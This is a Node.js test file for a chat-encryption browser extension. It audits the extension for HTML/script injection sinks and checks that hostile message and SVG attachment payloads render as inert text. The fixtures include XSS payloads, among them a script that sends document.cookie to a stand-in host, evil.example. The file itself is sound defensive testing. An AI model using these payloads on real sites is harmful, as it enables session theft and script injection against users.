'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { SHARED_ENCRYPTION_KEY, SHARED_KEY_BUFFER, encryptEnvelope } = require('../bridge/crypto');
const extBg = require('../extension/background');

const EXT_DIR = path.resolve(__dirname, '..', 'extension');
const GUILD_ID = '123456789012345678';

test('static XSS audit: extension contains zero HTML/script injection sinks', () => {
  const files = ['background.js', 'content.js', 'popup.js', 'popup.html'];
  const forbiddenPatterns = [
    /\binnerHTML\b/,
    /\bouterHTML\b/,
    /\binsertAdjacentHTML\b/,
    /\bdocument\.write\b/,
    /\beval\s*\(/,
    /\bnew\s+Function\b/,
    /\bjavascript:/i,
    /\bsetTimeout\s*\(\s*['"`]/,
    /\bsetInterval\s*\(\s*['"`]/,
    /\bsrcdoc\b/i,
  ];

  for (const file of files) {
    const src = fs.readFileSync(path.join(EXT_DIR, file), 'utf8');
    for (const pattern of forbiddenPatterns) {
      assert.doesNotMatch(src, pattern, `${file} matched forbidden XSS sink ${pattern}`);
    }
  }

  const popupHtml = fs.readFileSync(path.join(EXT_DIR, 'popup.html'), 'utf8');
  assert.doesNotMatch(popupHtml, /\son[a-z]+\s*=/i, 'popup.html must not contain inline event handlers');
  assert.doesNotMatch(popupHtml, /<script(?![^>]*\bsrc="popup\.js")[^>]*>/i, 'popup.html must not contain inline scripts');
});

class StrictFakeElement {
  constructor(tagName) {
    const lowered = String(tagName).toLowerCase();
    if (['script', 'iframe', 'object', 'embed'].includes(lowered)) {
      throw new Error(`XSS guard: forbidden element <${lowered}> created`);
    }
    this.tagName = lowered.toUpperCase();
    this.children = [];
    this.attributes = new Map();
    this.parentElement = null;
    this._textContent = '';
    this._src = '';
    this._href = '';
    this.className = '';
    this.style = {};
    this.hidden = false;
    this.disabled = false;
    this.type = '';
    this.value = '';
    this.placeholder = '';
    this.maxLength = 0;
    this.controls = false;
    this.playsInline = false;
    this.alt = '';
    this.download = '';
    this.isConnected = true;
    this._shadow = null;
    this._classes = new Set();
    this.classList = {
      add: (...cls) => cls.forEach((c) => this._classes.add(c)),
      remove: (...cls) => cls.forEach((c) => this._classes.delete(c)),
      contains: (c) => this._classes.has(c),
      toggle: (c, force) => {
        if (force === undefined) {
          if (this._classes.has(c)) this._classes.delete(c);
          else this._classes.add(c);
        } else if (force) {
          this._classes.add(c);
        } else {
          this._classes.delete(c);
        }
      },
    };
  }

  get src() {
    return this._src;
  }
  set src(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob src forbidden (${s})`);
    }
    this._src = s;
  }

  get href() {
    return this._href;
  }
  set href(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob href forbidden (${s})`);
    }
    this._href = s;
  }

  get innerHTML() {
    throw new Error('XSS guard: innerHTML read forbidden');
  }
  set innerHTML(_) {
    throw new Error('XSS guard: innerHTML write forbidden');
  }
  get outerHTML() {
    throw new Error('XSS guard: outerHTML read forbidden');
  }
  set outerHTML(_) {
    throw new Error('XSS guard: outerHTML write forbidden');
  }
  insertAdjacentHTML() {
    throw new Error('XSS guard: insertAdjacentHTML forbidden');
  }

  get textContent() {
    if (this.children.length === 0) return this._textContent;
    return this.children.map((c) => c.textContent).join('');
  }
  set textContent(val) {
    this._textContent = String(val);
    this.children = [];
  }

  setAttribute(name, value) {
    if (/^on/i.test(name)) {
      throw new Error(`XSS guard: event attribute ${name} forbidden`);
    }
    if (/^(href|src)$/i.test(name) && /^\s*javascript:/i.test(String(value))) {
      throw new Error(`XSS guard: javascript: URL in ${name} forbidden`);
    }
    this.attributes.set(name, String(value));
  }

  getAttribute(name) {
    return this.attributes.has(name) ? this.attributes.get(name) : null;
  }

  appendChild(child) {
    child.parentElement = this;
    this.children.push(child);
    return child;
  }

  insertAdjacentElement(pos, elem) {
    if (pos !== 'afterend' || !this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    elem.parentElement = this.parentElement;
    this.parentElement.children.splice(idx + 1, 0, elem);
  }

  get nextElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return this.parentElement.children[idx + 1] || null;
  }

  get previousElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return idx > 0 ? this.parentElement.children[idx - 1] : null;
  }

  remove() {
    if (!this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    if (idx >= 0) this.parentElement.children.splice(idx, 1);
    this.parentElement = null;
    this.isConnected = false;
  }

  attachShadow(opts) {
    assert.equal(opts.mode, 'closed', 'Shadow DOM must be closed to isolate decrypted UI');
    this._shadow = new StrictFakeElement('shadow-root');
    return this._shadow;
  }

  addEventListener() {}
  focus() {}
}

test('dynamic XSS test: hostile Signal payloads render strictly as inert textContent inside closed Shadow DOM', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const xssSender = 'Alice <img src=x onerror=alert(1)>';
  const xssQuote = '"><svg/onload=alert(2)>';
  const xssBody = '<script>fetch("https://evil.example/?c="+document.cookie)</script> javascript:alert(3)';

  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: xssSender,
      t: 1734316322000,
      b: xssBody,
      q: { s: 'Bob <script>', b: xssQuote },
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('div');
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  messageWrapper.appendChild(messageContent);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };

  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 40));

  assert.equal(messageContent.classList.contains('sb-cipher-hidden'), true);
  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost, 'Decrypted card host must be inserted after ciphertext node');
  assert.equal(cardHost.getAttribute('data-sb-card'), '1');
  assert.ok(cardHost._shadow, 'Card must use closed Shadow DOM');

  const renderedText = cardHost._shadow.textContent;
  assert.ok(renderedText.includes(xssSender), 'Sender payload rendered literally as text');
  assert.ok(renderedText.includes(xssQuote), 'Quote payload rendered literally as text');
  assert.ok(renderedText.includes(xssBody), 'Body payload rendered literally as text');
});

test('dynamic XSS test: SVG attachment (image/svg+xml) never renders inline <img> and offers inert download only', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const svgBytes = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>');
  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: 'Mallory',
      t: 1734316322000,
      b: 'look at this',
      a: [{ f: 'att-0.sb1', n: 'evil<script>.svg', m: 'image/svg+xml', z: svgBytes.length }],
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('li');
  messageWrapper.id = 'chat-messages-1';
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  const attLink = new StrictFakeElement('a');
  attLink.setAttribute('href', 'https://cdn.discordapp.com/attachments/1/2/att-0.sb1');
  messageWrapper.appendChild(messageContent);
  messageWrapper.appendChild(attLink);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };
  messageWrapper.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);
  body.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);

  const createdBlobs = [];
  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    Blob: class {
      constructor(parts, opts) {
        this.parts = parts;
        this.type = opts?.type;
        createdBlobs.push(this);
      }
    },
    URL: class extends URL {
      static createObjectURL() {
        return 'blob:https://discord.com/safe-id';
      }
      static revokeObjectURL() {}
    },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          if (msg.type === 'decrypt-attachment') {
            return { ok: true, bytes: svgBytes };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 50));

  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost && cardHost._shadow);
  function collectTags(node, out = []) {
    out.push(node.tagName);
    for (const c of node.children || []) collectTags(c, out);
    return out;
  }
  const tags = collectTags(cardHost._shadow);
  assert.equal(tags.includes('IMG'), false, 'SVG must NEVER render inline as <img>');
  assert.equal(createdBlobs.length, 0, 'No inline blob created until user explicitly clicks Download');
  assert.ok(cardHost._shadow.textContent.includes('evil<script>.svg'));
  assert.ok(cardHost._shadow.textContent.includes('Download'));
});

test('chat-bar Enter intercepts and encrypts when enabled, and passes through plaintext when disabled', async () => {
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  function setupChatSandbox(enabled) {
    const keydownListeners = [];
    const sentMessages = [];
    const dispatched = [];

    const root = new StrictFakeElement('html');
    const head = new StrictFakeElement('head');
    const body = new StrictFakeElement('body');
    const textbox = new StrictFakeElement('div');
    textbox.setAttribute('role', 'textbox');
    textbox.setAttribute('data-slate-editor', 'true');
    textbox.textContent = 'secret chat bar msg';
    textbox.closest = (sel) => (sel === 'div[role="textbox"][data-slate-editor="true"]' ? textbox : null);
    textbox.addEventListener = (type, fn) => {
      if (type === 'keydown') keydownListeners.push(fn);
    };
    textbox.dispatchEvent = (ev) => {
      dispatched.push(ev);
      if (ev.type === 'paste' && ev.clipboardData) {
        textbox.textContent = ev.clipboardData.getData('text/plain');
      }
      if (ev.type === 'keydown') {
        for (const fn of winListeners) fn(ev);
      }
    };
    body.appendChild(textbox);
    root.appendChild(head);
    root.appendChild(body);

    const winListeners = [];
    const sandbox = {
      document: {
        documentElement: root,
        head,
        body,
        createElement: (tag) => new StrictFakeElement(tag),
        createElementNS: (_ns, tag) => new StrictFakeElement(tag),
        createRange: () => ({ selectNodeContents() {} }),
        getElementById: () => null,
        querySelector: () => null,
        querySelectorAll: () => [],
      },
      location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
      window: {
        addEventListener(type, fn) {
          if (type === 'keydown') winListeners.push(fn);
        },
        getSelection: () => ({ removeAllRanges() {}, addRange() {} }),
      },
      DataTransfer: class {
        constructor() {
          this.map = new Map();
        }
        setData(k, v) {
          this.map.set(k, v);
        }
        getData(k) {
          return this.map.get(k) || '';
        }
      },
      ClipboardEvent: class {
        constructor(type, init) {
          this.type = type;
          this.clipboardData = init.clipboardData;
        }
      },
      KeyboardEvent: class {
        constructor(type, init) {
          this.type = type;
          Object.assign(this, init);
        }
      },
      requestAnimationFrame: (fn) => setTimeout(fn, 0),
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      browser: {
        runtime: {
          onMessage: { addListener() {} },
          sendMessage: async (msg) => {
            sentMessages.push(msg);
            if (msg.type === 'get-public-state') {
              return { guildId: GUILD_ID, enabled, configured: true };
            }
            if (msg.type === 'encrypt') {
              const envelopes = await extBg.encryptBodyWithKey(msg.body, msg.guildId, webKey);
              return { ok: true, envelopes };
            }
            return null;
          },
        },
      },
    };

    const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
    vm.runInNewContext(contentSrc, sandbox);
    return { textbox, winListeners, sentMessages, dispatched };
  }

  // 1. Enabled -> Enter is prevented, encrypted to [SB1:...], and re-dispatched as Enter
  const on = setupChatSandbox(true);
  await new Promise((r) => setTimeout(r, 30));
  let prevented = false;
  let stopped = false;
  for (const fn of on.winListeners) {
    await fn({
      key: 'Enter',
      shiftKey: false,
      ctrlKey: false,
      altKey: false,
      metaKey: false,
      isComposing: false,
      target: on.textbox,
      preventDefault() {
        prevented = true;
      },
      stopImmediatePropagation() {
        stopped = true;
      },
    });
  }
  assert.equal(prevented, true);
  assert.equal(stopped, true);
  assert.ok(on.textbox.textContent.startsWith('[SB1:'));
  assert.ok(on.sentMessages.some((m) => m.type === 'encrypt' && m.body === 'secret chat bar msg'));
  assert.ok(on.dispatched.some((ev) => ev.type === 'keydown' && ev.key === 'Enter'));

  // 2. Disabled/Paused -> Enter passes through untouched without encrypting
  const off = setupChatSandbox(false);
  await new Promise((r) => setTimeout(r, 30));
  let offPrevented = false;
  for (const fn of off.winListeners) {
    await fn({
      key: 'Enter',
      shiftKey: false,
      ctrlKey: false,
      altKey: false,
      metaKey: false,
      isComposing: false,
      target: off.textbox,
      preventDefault() {
        offPrevented = true;
      },
      stopImmediatePropagation() {},
    });
  }
  assert.equal(offPrevented, false);
  assert.equal(off.textbox.textContent, 'secret chat bar msg');
  assert.equal(off.sentMessages.some((m) => m.type === 'encrypt'), false);
});
